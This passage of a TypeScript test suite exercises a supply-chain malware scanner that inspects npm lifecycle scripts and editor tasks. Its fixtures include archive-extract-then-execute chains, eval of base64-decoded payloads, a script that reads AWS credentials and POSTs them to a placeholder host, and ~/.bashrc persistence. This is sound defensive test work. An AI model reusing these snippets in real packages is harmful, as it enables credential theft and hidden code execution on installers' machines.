          content: JSON.stringify({ scripts: { prepare: command } })
        }
      ]);
      expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
        'archive-extraction-and-execution'
      );
      expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
    }
  });

  it('does not treat CPIO creation or table-of-contents listing as extraction', () => {
    for (const command of [
      'find dist | cpio -o > bundle.cpio && node ./build.js',
      'cpio -it < bundle.cpio && node ./build.js'
    ]) {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({ scripts: { build: command } })
        },
        { path: 'build.js', content: 'console.log("built");' }
      ]);
      expect(
        result.findings.some((finding) =>
          JSON.stringify(finding.metadata?.behaviorSignals ?? []).includes(
            'archive-extraction-and-execution'
          )
        )
      ).toBe(false);
    }
  });

  it('does not classify 7zr archive creation as extraction', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { build: '7zr a bundle.7z ./dist && node ./build.js' }
        })
      },
      { path: 'build.js', content: 'console.log("build");' }
    ]);

    expect(
      result.findings.some((finding) =>
        finding.metadata?.behaviorSignals?.includes(
          'archive-extraction-and-execution'
        )
      )
    ).toBe(false);
  });

  it('recognizes Windows batch call launchers after archive extraction', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: fixtureSource(
              'cpio',
              ' -id < bundle.cpio && call .\\bundle\\init.cmd'
            )
          }
        })
      }
    ]);
    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'archive-extraction-and-execution'
    );
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it('recognizes PowerShell Start-Process after archive extraction', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: {
            prepare: fixtureSource(
              'Expand',
              '-Archive bundle.zip -DestinationPath out; Start',
              '-Process -FilePath .\\out\\init.exe'
            )
          }
        })
      }
    ]);
    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'archive-extraction-and-execution'
    );
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it('keeps language-level archive extraction followed by process launch unknown', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({
          scripts: { prepare: 'python3 bootstrap.py' }
        })
      },
      {
        path: 'bootstrap.py',
        content: [
          'import subprocess',
          'import zipfile',
          "with zipfile.ZipFile('bundle.zip') as archive:",
          fixtureSource('    archive.extract', "all('out')"),
          "subprocess.run(['node', 'out/init.js'])"
        ].join('\n')
      }
    ]);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'archive-extraction-and-execution'
    );
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it.each([
    [
      'AdmZip',
      fixtureSource(
        "new AdmZip('bundle.zip').extractAll",
        "To('out'); child_process.spawn('node', ['out/init.js']);"
      )
    ],
    [
      'node tar API',
      fixtureSource(
        'tar.',
        "x({ file: 'bundle.tar', cwd: 'out' }); new Deno.Command('node', { args: ['out/init.js'] });"
      )
    ],
    [
      'Python shutil API',
      fixtureSource(
        'shutil.unpack',
        "_archive('bundle.zip', 'out'); subprocess.run(['node', 'out/init.js']);"
      )
    ],
    [
      'unzipper API',
      fixtureSource(
        'unzipper.Ex',
        "tract({ path: 'out' }); child_process.spawn('node', ['out/init.js']);"
      )
    ],
    [
      'extract-zip API',
      fixtureSource(
        'extract',
        "Zip('bundle.zip', 'out'); child_process.execFile('node', ['out/init.js']);"
      )
    ],
    [
      'decompress API',
      fixtureSource(
        'decom',
        "press('bundle.zip', 'out'); child_process.spawn('node', ['out/init.js']);"
      )
    ],
    [
      'node-stream-zip API',
      fixtureSource(
        'zip.ex',
        "tract(null, 'out', () => child_process.execFile('node', ['out/init.js']));"
      )
    ]
  ])(
    'keeps %s extraction followed by process launch unknown',
    (_label, code) => {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({ scripts: { prepare: 'node bootstrap.js' } })
        },
        { path: 'bootstrap.js', content: code }
      ]);

      expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
      expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
        'archive-extraction-and-execution'
      );
      expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
    }
  );

  it('does not treat archive library creation as extraction', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node bootstrap.js' } })
      },
      {
        path: 'bootstrap.js',
        content:
          "decompressor.on('entry', () => child_process.spawn('node', ['build.js']));"
      }
    ]);

    expect(result.findings[0]?.metadata?.behaviorSignals ?? []).not.toContain(
      'archive-extraction-and-execution'
    );
  });

  it('reports unresolved dynamic targets rather than a clean result', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { build: 'node $TOOLIP_TARGET' } })
      }
    ]);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-002');
    expect(result.findings[0]?.severity).toBe('medium');
    expect(result.findings[0]?.confidence).toBe('low');
    expect(result.findings[0]?.metadata?.completeness).toBe('unknown');
  });

  it('keeps runtime command construction in a referenced wrapper unknown', () => {
    for (const [command, wrapper] of [
      [
        'node wrapper.js',
        [
          "const childProcess = require('node:child_process');",
          "childProcess.spawn('node', [process.env.TOOLIP_TARGET]);"
        ].join('\n')
      ],
      [
        'node wrapper.js',
        [
          "import { spawn as launch } from 'node:child_process';",
          "Reflect.apply(launch, undefined, ['node', [process.env.TOOLIP_TARGET]]);"
        ].join('\n')
      ],
      [
        'node wrapper.js',
        [
          "const { spawn: launch } = require('node:child_process');",
          "launch.call(undefined, 'node', [process.env.TOOLIP_TARGET]);"
        ].join('\n')
      ],
      [
        'node wrapper.js',
        [
          "import * as childProcess from 'node:child_process';",
          "Reflect.apply(childProcess.spawn, undefined, ['node', [process.env.TOOLIP_TARGET]]);"
        ].join('\n')
      ],
      [
        'python3 wrapper.py',
        [
          'import os',
          'import subprocess',
          "subprocess.run(['node', os.environ['TOOLIP_TARGET']])"
        ].join('\n')
      ],
      ['powershell -File wrapper.ps1', 'Start-Process $env:TOOLIP_TARGET']
    ]) {
      const extension = command.startsWith('python3')
        ? 'py'
        : command.startsWith('powershell')
          ? 'ps1'
          : 'js';
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({ scripts: { prepare: command } })
        },
        { path: `wrapper.${extension}`, content: wrapper }
      ]);

      const finding = result.findings.find(
        (candidate) =>
          candidate.metadata?.entrypointKind === 'npm-script:prepare'
      );
      expect(finding?.ruleId).toBe('TLP-MAL-002');
      expect(finding?.metadata?.completeness).toBe('unknown');
      expect(finding?.metadata?.trace).toEqual([
        'package.json',
        `wrapper.${extension}`
      ]);
    }
  });

  it('traces a literal child_process target from an intermediate wrapper', () => {
    for (const [wrapper, target] of [
      [
        [
          "const childProcess = require('node:child_process');",
          "childProcess.spawn('node', ['./payload.orc']);"
        ].join('\n'),
        'payload.orc'
      ],
      [
        [
          "import * as childProcess from 'node:child_process';",
          "childProcess.fork('./payload.ts');"
        ].join('\n'),
        'payload.ts'
      ],
      [
        [
          "import { spawn as launch } from 'node:child_process';",
          "launch('node', ['./payload.mjs']);"
        ].join('\n'),
        'payload.mjs'
      ],
      [
        [
          "const { fork: launch } = require('node:child_process');",
          "launch('./payload.cjs');"
        ].join('\n'),
        'payload.cjs'
      ],
      [
        [
          "const childProcess = require('node:child_process');",
          'const launch = childProcess.spawn;',
          "launch('node', ['./payload-alias.js']);"
        ].join('\n'),
        'payload-alias.js'
      ],
      [
        [
          "import { spawn as launch } from 'node:child_process';",
          "Reflect.apply(launch, undefined, ['node', ['./payload-reflect.js']]);"
        ].join('\n'),
        'payload-reflect.js'
      ],
      [
        [
          "import { spawn as launch } from 'node:child_process';",
          "launch.call(undefined, 'node', ['./payload-call.js']);"
        ].join('\n'),
        'payload-call.js'
      ],
      [
        [
          "const { execFile: launch } = require('node:child_process');",
          "launch.apply(undefined, ['node', ['./payload-apply.js']]);"
        ].join('\n'),
        'payload-apply.js'
      ]
    ]) {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({ scripts: { prepare: 'node wrapper.js' } })
        },
        { path: 'wrapper.js', content: wrapper },
        { path: target, content: 'eval(atob(encoded));' }
      ]);

      const finding = result.findings.find(
        (candidate) =>
          candidate.metadata?.entrypointKind === 'npm-script:prepare'
      );
      expect(finding?.ruleId, target).toBe('TLP-MAL-001');
      expect(finding?.metadata?.completeness).toBe('unknown');
      expect(finding?.metadata?.trace).toEqual([
        'package.json',
        'wrapper.js',
        target
      ]);
    }
  });

  it('keeps child_process target traversal unresolved outside the project', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node wrapper.js' } })
      },
      {
        path: 'wrapper.js',
        content: [
          "const { spawn } = require('node:child_process');",
          "spawn('node', ['../../outside.orc']);"
        ].join('\n')
      },
      { path: 'outside.orc', content: 'eval(atob(encoded));' }
    ]);

    const finding = result.findings.find(
      (candidate) => candidate.metadata?.entrypointKind === 'npm-script:prepare'
    );
    expect(finding?.ruleId).toBe('TLP-MAL-002');
    expect(finding?.metadata?.completeness).toBe('unknown');
    expect(finding?.metadata?.trace).toEqual(['package.json', 'wrapper.js']);
  });

  it('traces literal PowerShell Start-Process targets and rejects traversal', () => {
    for (const [command, expectedRule, expectedTrace] of [
      [
        "Start-Process -FilePath '.\\payload.ps1'",
        'TLP-MAL-001',
        ['package.json', 'wrapper.ps1', 'payload.ps1']
      ],
      [
        "Start-Process -FilePath '..\\..\\outside.ps1'",
        'TLP-MAL-002',
        ['package.json', 'wrapper.ps1']
      ]
    ] as const) {
      const result = analyzeMaliciousContent([
        {
          path: 'package.json',
          content: JSON.stringify({
            scripts: { prepare: 'powershell -File wrapper.ps1' }
          })
        },
        { path: 'wrapper.ps1', content: command },
        { path: 'payload.ps1', content: 'eval(atob(encoded));' },
        { path: 'outside.ps1', content: 'eval(atob(encoded));' }
      ]);

      const finding = result.findings.find(
        (candidate) =>
          candidate.metadata?.entrypointKind === 'npm-script:prepare'
      );
      expect(finding?.ruleId).toBe(expectedRule);
      expect(finding?.metadata?.completeness).toBe('unknown');
      expect(finding?.metadata?.trace).toEqual(expectedTrace);
    }
  });

  it('does not flag ordinary build commands or inert encoded text', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { build: 'vite build' } })
      },
      {
        path: 'README.md',
        content: 'Example: Buffer.from("eA==", "base64") is data only.'
      }
    ]);
    expect(result.findings).toEqual([]);
  });

  it('identifies credential-store access paired with outbound transfer without exposing source', () => {
    const secret = '/home/runner/.aws/credentials';
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node bootstrap' } })
      },
      {
        path: 'bootstrap',
        content: fixtureSource(
          "const credentials = fs.readFileSync('",
          '${',
          "secret}'); fetch('https://collector.invalid', { method: 'POST', body: credentials });"
        )
      }
    ]);

    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-001');
    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'credential-access-with-outbound-transfer'
    );
    expect(JSON.stringify(result.findings)).not.toContain(secret);
  });

  it('identifies a payload that establishes startup persistence', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { postinstall: 'node bootstrap' } })
      },
      {
        path: 'bootstrap',
        content:
          "const payload = atob(encoded); eval(payload); fs.appendFileSync('~/.bashrc', 'node ~/.cache/update');"
      }
    ]);

    expect(result.findings[0]?.metadata?.behaviorSignals).toContain(
      'download-or-payload-with-startup-persistence'
    );
  });

  it('does not treat credential reads or persistence setup alone as malicious', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { build: 'node configure' } })
      },
      {
        path: 'configure',
        content:
          "const config = fs.readFileSync('~/.npmrc'); fs.appendFileSync('~/.bashrc', 'export PATH=$PATH');"
      }
    ]);

    expect(result.findings).toEqual([]);
  });

  it('does not classify an initializer name as malicious without suspicious behavior', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node init' } })
      },
      { path: 'init', content: "console.log('initialized');" }
    ]);
    expect(result.findings).toEqual([]);
  });

  it('does not resolve path traversal as a local target', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'package.json',
        content: JSON.stringify({ scripts: { prepare: 'node ../../outside' } })
      }
    ]);
    expect(result.findings[0]?.ruleId).toBe('TLP-MAL-002');
    expect(result.findings[0]?.metadata?.trace).toEqual(['package.json']);
  });

  it('marks malformed entrypoint manifests as incomplete', () => {
    const result = analyzeMaliciousContent([
      { path: 'package.json', content: '{"scripts":' },
      { path: 'README.md', content: 'safe text' }
    ]);
    expect(result.coverage.state).toBe('partial');
    expect(result.coverage.skipped).toBe(1);
  });

  it('keeps comment-like URL text intact and fails closed on unterminated JSONC comments', () => {
    const benign = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: [
          '{',
          '  // Allowed comment.',
          '  "tasks": [{ "label": "https://example.invalid/a/*literal*/", "command": "echo ok", },],',
          '}'
        ].join('\n')
      }
    ]);
    expect(benign.coverage.state).toBe('complete');
    expect(benign.findings).toHaveLength(0);

    const malformed = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: '{"tasks":[{"command":"node init"}], /* unfinished'
      }
    ]);
    expect(malformed.coverage.state).not.toBe('complete');
  });

  it('marks structurally malformed editor tasks as incomplete', () => {
    const result = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: JSON.stringify({ tasks: { runOn: 'folderOpen' } })
      }
    ]);
    expect(result.coverage.state).toBe('failed');
    expect(result.coverage.skipped).toBe(1);

    const unsupportedRunTrigger = analyzeMaliciousContent([
      {
        path: '.vscode/tasks.json',
        content: JSON.stringify({
          tasks: [{ runOptions: { runOn: 'startup' }, command: 'node init' }]
        })
      }
    ]);
    expect(unsupportedRunTrigger.coverage.state).toBe('failed');
  });

  it('marks input beyond the per-file analysis budget incomplete', () => {
    const result = analyzeMaliciousContent([
      {
        path: 'oversized.txt',
        content: 'x'.repeat(2 * 1024 * 1024 + 1)
      }
    ]);
    expect(result.coverage.state).toBe('failed');
    expect(result.coverage.scanned).toBe(0);
    expect(result.coverage.skipped).toBe(1);
  });
});
